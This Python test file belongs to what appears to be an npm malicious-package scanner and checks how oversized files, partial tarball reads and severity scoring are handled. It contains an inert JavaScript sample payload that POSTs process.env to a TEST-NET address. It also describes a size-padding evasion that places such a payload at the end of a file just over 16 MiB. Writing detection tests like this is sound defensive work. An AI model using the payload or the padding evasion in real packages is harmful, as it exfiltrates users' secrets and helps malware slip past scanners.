"""Step 4 W6: oversized files and packages. A file over `MAX_FILE_BYTES` is read in its first
and last 2 MiB and gets `static.oversized-source` (LOW 1, or MEDIUM 3 when the install hooks or
entry points load it); a version without an install hook over the 16 MB cap is streamed up to
`HOOKLESS_STREAM_MAX` (32 MiB declared) and marked partial. Inert fixtures: the payload is
text with a TEST-NET address, built in the test, and nothing runs."""

import json
from collections.abc import Mapping
from datetime import UTC, datetime
from pathlib import Path

from conftest import Router, TarEntry, make_tar_gz, sri_sha512
from kitsunox.core.models import (
    ArtifactRef,
    Candidate,
    Change,
    Finding,
    PackageBatch,
    PackageVersionRef,
    PublishInfo,
    Severity,
    VersionSnapshot,
)
from kitsunox.core.run import DataDir
from kitsunox.core.scoring import GENERIC_LOW, score
from kitsunox.ecosystems.npm.registry import NpmEcosystem
from kitsunox.rules.partial import PartialRead
from kitsunox.rules.static import (
    OVERSIZED_LOADED_NOTE,
    RULES,
    NulInSource,
    OversizedSource,
)
from kitsunox.stages.funnel import code_facts
from kitsunox.stages.ingest import write_jsonl
from kitsunox.stages.static import (
    HOOKLESS_STREAM_MAX,
    MAX_FILE_BYTES,
    PARTIAL_POLICY,
    ArtifactFiles,
    ContentCache,
    LoadedFiles,
    analyse,
    analyse_batch,
    partial_base,
    record_static,
)
from kitsunox.util.archive import stream_tar_gz

PAYLOAD = (
    b'const cp = require("child_process");\n'
    b'new Function("require", "return 1")(require);\n'
    b'fetch("http://198.51.100.7:8080/c", {method: "POST", body: JSON.stringify(process.env)});\n'
)
FILLER_LINE = b"var a = 1;\n"
SIZE = 16_777_419  # the bypass of `scratch-step4/bypass-ideas`: just over 16 MiB


def padded(size: int = SIZE, payload: bytes = PAYLOAD, head: bytes = b"") -> bytes:
    """A JavaScript file of exactly `size` bytes: `head`, filler lines, then `payload` last."""
    room = size - len(head) - len(payload)
    lines, rest = divmod(room, len(FILLER_LINE))
    return head + FILLER_LINE * lines + b" " * rest + payload


BIG = padded()
FINDING = "static.function-require"


def ids(matches: object) -> set[str]:
    return {m.rule_id for m in matches}  # type: ignore[attr-defined]


def medium_plus(findings: tuple[Finding, ...]) -> list[str]:
    return sorted(
        f"{f.rule_id}:{f.severity.value}"
        for f in findings
        if f.severity not in (Severity.INFO, Severity.LOW)
    )


def test_the_bypass_file_is_read_in_its_head_and_tail() -> None:
    assert len(BIG) == SIZE > MAX_FILE_BYTES
    matches = analyse(BIG)
    assert ids(matches) == ids(analyse(PAYLOAD)) | {OversizedSource.id}
    (function,) = [m for m in matches if m.rule_id == FINDING]
    # Its line in the whole file: the tail's line counts the lines before the tail.
    assert function.line == BIG.count(b"\n", 0, BIG.index(b"new Function")) + 1
    (oversized,) = [m for m in matches if m.rule_id == OversizedSource.id]
    assert (oversized.severity, oversized.weight) == (Severity.LOW, 1.0)
    assert "16,777,419 bytes" in oversized.explanation
    assert f"{SIZE - 4 * 1024 * 1024:,} bytes between them were not" in oversized.explanation


def test_the_head_is_read_and_the_middle_is_not() -> None:
    """A payload in the first 2 MiB is found; one in the unread middle is not (the limit the
    finding states)."""
    at_head = padded(payload=b"", head=PAYLOAD)
    assert FINDING in ids(analyse(at_head))
    middle = len(BIG) // 2
    in_middle = BIG[:middle] + PAYLOAD + BIG[middle + len(PAYLOAD) : -len(PAYLOAD)]
    in_middle += b" " * (SIZE - len(in_middle))
    assert ids(analyse(in_middle)) == {OversizedSource.id}


def test_a_file_at_the_limit_is_read_whole_with_no_finding_of_its_own() -> None:
    exact = padded(MAX_FILE_BYTES)
    assert len(exact) == MAX_FILE_BYTES
    assert ids(analyse(exact)) == ids(analyse(PAYLOAD))


def test_nul_in_source_reads_only_the_head() -> None:
    tail_nul = padded(payload=b"/*\x00*/\n" + PAYLOAD)
    assert NulInSource.id not in ids(analyse(tail_nul, source=True))
    head_nul = padded(head=b"/*\x00*/\n")
    assert NulInSource.id in ids(analyse(head_nul, source=True))


def test_an_oversized_binary_is_still_skipped() -> None:
    """The one file over 16 MB in the 1,454 development-slice tarballs was an `.mp4`."""
    mp4 = b"\x00\x00\x00\x20ftypisom" + bytes(range(256)) * (SIZE // 256 + 1)
    assert analyse(mp4) == ()
    assert analyse(b"\x7fELF\x02\x01\x01\x00" + BIG) == ()


def test_the_content_cache_keeps_an_oversized_file(tmp_path: Path) -> None:
    cache = ContentCache(tmp_path / "static.sqlite", RULES)
    first = cache.matches("ab" * 32, BIG)
    assert ids(first) == ids(analyse(BIG))
    assert cache.matches("ab" * 32, b"") == first  # from the cache
    cache.close()


def test_the_rule_is_versioned_and_not_generic() -> None:
    assert any(isinstance(r, OversizedSource) for r in RULES)
    assert OversizedSource.version == 1
    assert OversizedSource().evaluate_text("anything") == ()
    assert OversizedSource.id not in GENERIC_LOW
    assert PartialRead.version == 2


# --- through Stage 2: who loads the file ----------------------------------------------------


def snapshot(version: str, *, size: int | None = None, hook: bool = False) -> VersionSnapshot:
    return VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name="kx", version=version),
        publish=PublishInfo(published_at=datetime(2026, 12, 18, tzinfo=UTC)),
        manifest={"scripts": {"postinstall": "node setup.js"}} if hook else {},
        artifact=ArtifactRef(
            url=f"https://r.test/kx-{version}.tgz", integrity="sha512-x", unpacked_size=size
        ),
    )


def stage2(
    files: Mapping[str, bytes], tmp_path: Path, base: Mapping[str, bytes] | None = None
) -> tuple[Finding, ...]:
    """Stage 2's findings for version 1.0.1 (`files`) of a package whose base 1.0.0 is
    `base` (empty by default)."""
    batch = PackageBatch(
        ecosystem="npm",
        name="kx",
        base=snapshot("1.0.0"),
        versions=(Candidate(change=Change(new=snapshot("1.0.1"), previous=snapshot("1.0.0"))),),
    )
    cache = ContentCache(tmp_path / "static.sqlite", RULES)
    trees = {"1.0.0": dict(base or {}), "1.0.1": files}
    (read,) = analyse_batch(batch, lambda s: trees[s.ref.version], cache).versions
    cache.close()
    return read.findings


def oversized(findings: tuple[Finding, ...]) -> Finding:
    (found,) = [f for f in findings if f.rule_id == OversizedSource.id]
    return found


def manifest(**fields: object) -> bytes:
    return json.dumps({"name": "kx", **fields}).encode()


def test_an_entry_point_that_is_oversized_is_medium(tmp_path: Path) -> None:
    findings = stage2({"package.json": manifest(main="dist/cli.js"), "dist/cli.js": BIG}, tmp_path)
    found = oversized(findings)
    assert (found.severity, found.weight) == (Severity.MEDIUM, 3.0)
    assert found.explanation.endswith(OVERSIZED_LOADED_NOTE)
    assert FINDING in {f.rule_id for f in findings}  # the payload at its end, read


def test_a_file_a_hook_runs_is_medium(tmp_path: Path) -> None:
    files = {
        "package.json": manifest(scripts={"postinstall": "node setup.js"}),
        "setup.js": BIG,
        "index.js": b"module.exports = 1;\n",
    }
    assert oversized(stage2(files, tmp_path)).severity is Severity.MEDIUM


def test_a_file_the_entry_requires_is_medium_though_the_follower_skips_it(
    tmp_path: Path,
) -> None:
    """The entry loader follows files of at most 4 MiB; a larger one it names runs all the
    same, so it counts as loaded (`static.file-demotion` v4)."""
    files = {
        "package.json": manifest(main="index.js"),
        "index.js": b'require("./lib/engine.js");\n',
        "lib/engine.js": BIG,
    }
    assert oversized(stage2(files, tmp_path)).severity is Severity.MEDIUM
    loaded = LoadedFiles("npm", files)
    assert loaded.named("lib/engine.js") and "lib/engine.js" in loaded
    # Without an oversized file nothing past the follower's caps counts.
    small = {**files, "lib/engine.js": b"module.exports = 2;\n"}
    assert LoadedFiles("npm", small).named("lib/engine.js")


def test_a_file_nothing_loads_is_low(tmp_path: Path) -> None:
    files = {"package.json": manifest(main="index.js"), "index.js": b"1;\n", "data/x.js": BIG}
    found = oversized(stage2(files, tmp_path))
    assert (found.severity, found.weight) == (Severity.LOW, 1.0)
    assert OVERSIZED_LOADED_NOTE not in found.explanation


def test_loaded_json_is_data_and_stays_low(tmp_path: Path) -> None:
    files = {
        "package.json": manifest(main="index.js"),
        "index.js": b'module.exports = require("./table.json");\n',
        "table.json": b"[" + b"1," * (SIZE // 2) + b"1]",
    }
    assert oversized(stage2(files, tmp_path)).severity is Severity.LOW


def test_the_same_loaded_bundle_in_the_previous_version_is_not_new(tmp_path: Path) -> None:
    """A CLI that ships a 17 MB bundle in every release is told once: the next release's
    finding is LOW, "not new" (the loaded note is no part of the comparison)."""
    files = {"package.json": manifest(main="dist/cli.js"), "dist/cli.js": BIG}
    base = {**files, "dist/cli.js": padded(SIZE + 1000, payload=b"")}
    found = oversized(stage2(files, tmp_path, base))
    assert found.severity is Severity.LOW and "not new" in found.explanation


def test_the_score_of_a_quiet_oversized_file(tmp_path: Path) -> None:
    quiet = padded(payload=b"module.exports = 1;\n")
    findings = stage2({"package.json": manifest(main="index.js"), "data/x.txt": quiet}, tmp_path)
    assert [f.rule_id for f in findings] == [OversizedSource.id]
    assert score(findings) == 1.0


# --- hookless versions over 16 MB: streamed and marked partial -------------------------------


def test_a_partial_read_keeps_an_oversized_text_file() -> None:
    """`PARTIAL_POLICY` v4: a text file over 16 MiB is kept while it fits the budget (until
    W6 it was omitted, so the hookless stream would have hidden the bypass file again)."""
    png = b"\x89PNG\r\n\x1a\n" + bytes(range(256)) * 64
    tarball = make_tar_gz(
        [
            TarEntry("package/package.json", manifest()),
            TarEntry("package/index.js", BIG),
            TarEntry("package/logo.png", png),
        ]
    )
    archive = stream_tar_gz([tarball], PARTIAL_POLICY, strip_components=1)
    assert archive.files["index.js"] == BIG
    assert [(o.path, o.reason) for o in archive.omitted] == [("logo.png", "binary")]
    assert PARTIAL_POLICY.version == 4 and PARTIAL_POLICY.max_file_bytes > MAX_FILE_BYTES


def test_a_hookless_partial_read_is_no_diff_base() -> None:
    """Decision 0021: a version read whole is never compared with a partially read base, and
    a hookless version over 16 MB is now read partially, so it is no base either."""

    class Streams:
        def fetch_artifact(self, artifact: ArtifactRef) -> dict[str, bytes]:
            raise AssertionError("a partial read never downloads the tarball whole")

        def fetch_artifact_partial(self, artifact: ArtifactRef, policy: object) -> None:
            raise AssertionError("not called here")

    files = ArtifactFiles(Streams())  # type: ignore[arg-type]
    large = snapshot("1.0.0", size=MAX_FILE_BYTES + 1)
    small = snapshot("1.0.1", size=1000)
    assert files.read_mode(large) == "partial" and files.read_mode(small) == "whole"
    assert partial_base(files, small, large)
    assert not partial_base(files, large, large)
    assert files.read_mode(snapshot("1.0.2", size=HOOKLESS_STREAM_MAX + 1)) is None


def test_record_static_streams_a_hookless_version_and_finds_the_payload(
    tmp_path: Path, router: Router
) -> None:
    """The bypass end to end: a package without a hook, over 16 MB, whose one JavaScript file
    is 16,777,419 bytes with the payload at its end. Before W6 Stage 2 exited with no files
    (`declared unpacked size`); now it streams the tarball and reads the file's tail."""
    data = DataDir(tmp_path / "data")
    package_json = manifest(main="index.js")
    png = b"\x89PNG\r\n\x1a\n" + bytes(range(256)) * 64
    tarball = make_tar_gz(
        [
            TarEntry("package/package.json", package_json),
            TarEntry("package/index.js", BIG),
            TarEntry("package/logo.png", png),
        ]
    )
    url = "https://r.test/kx-3.0.0.tgz"
    router.add_bytes(url, tarball)
    size = len(package_json) + len(BIG) + len(png)
    assert MAX_FILE_BYTES < size <= HOOKLESS_STREAM_MAX
    new = VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name="kx", version="3.0.0"),
        publish=PublishInfo(published_at=datetime(2026, 12, 18, tzinfo=UTC)),
        manifest={"name": "kx", "main": "index.js"},
        artifact=ArtifactRef(url=url, integrity=sri_sha512(tarball), unpacked_size=size),
    )
    write_jsonl(
        data.run_dir("r1") / "batches.jsonl",
        [
            PackageBatch(
                ecosystem="npm", name="kx", base=None, versions=(Candidate(change=Change(new=new)),)
            )
        ],
    )
    (result,) = record_static(data, "r1", NpmEcosystem, client=router.client())
    (version,) = result.versions
    decision = version.history[-1]
    assert decision.flagged and FINDING in decision.reason
    assert "partial read: 1 file" in decision.reason  # the PNG, only listed
    assert medium_plus(version.findings) == [f"{FINDING}:medium", f"{OversizedSource.id}:medium"]
    (partial,) = [f for f in version.findings if f.rule_id == PartialRead.id]
    assert "16 MB, 32 MB with an install hook" in partial.explanation


def test_gate2_sees_a_hookless_partial_read_as_partial() -> None:
    """A partial read with files omitted says so to gate 2 (`CodeFacts.partial`), as a hooked
    one always did."""
    png = b"\x89PNG\r\n\x1a\n" + bytes(range(256)) * 64
    tarball = make_tar_gz(
        [TarEntry("package/package.json", manifest()), TarEntry("package/logo.png", png)]
    )
    tree = stream_tar_gz([tarball], PARTIAL_POLICY, strip_components=1).tree()
    assert code_facts(tree, {}).partial
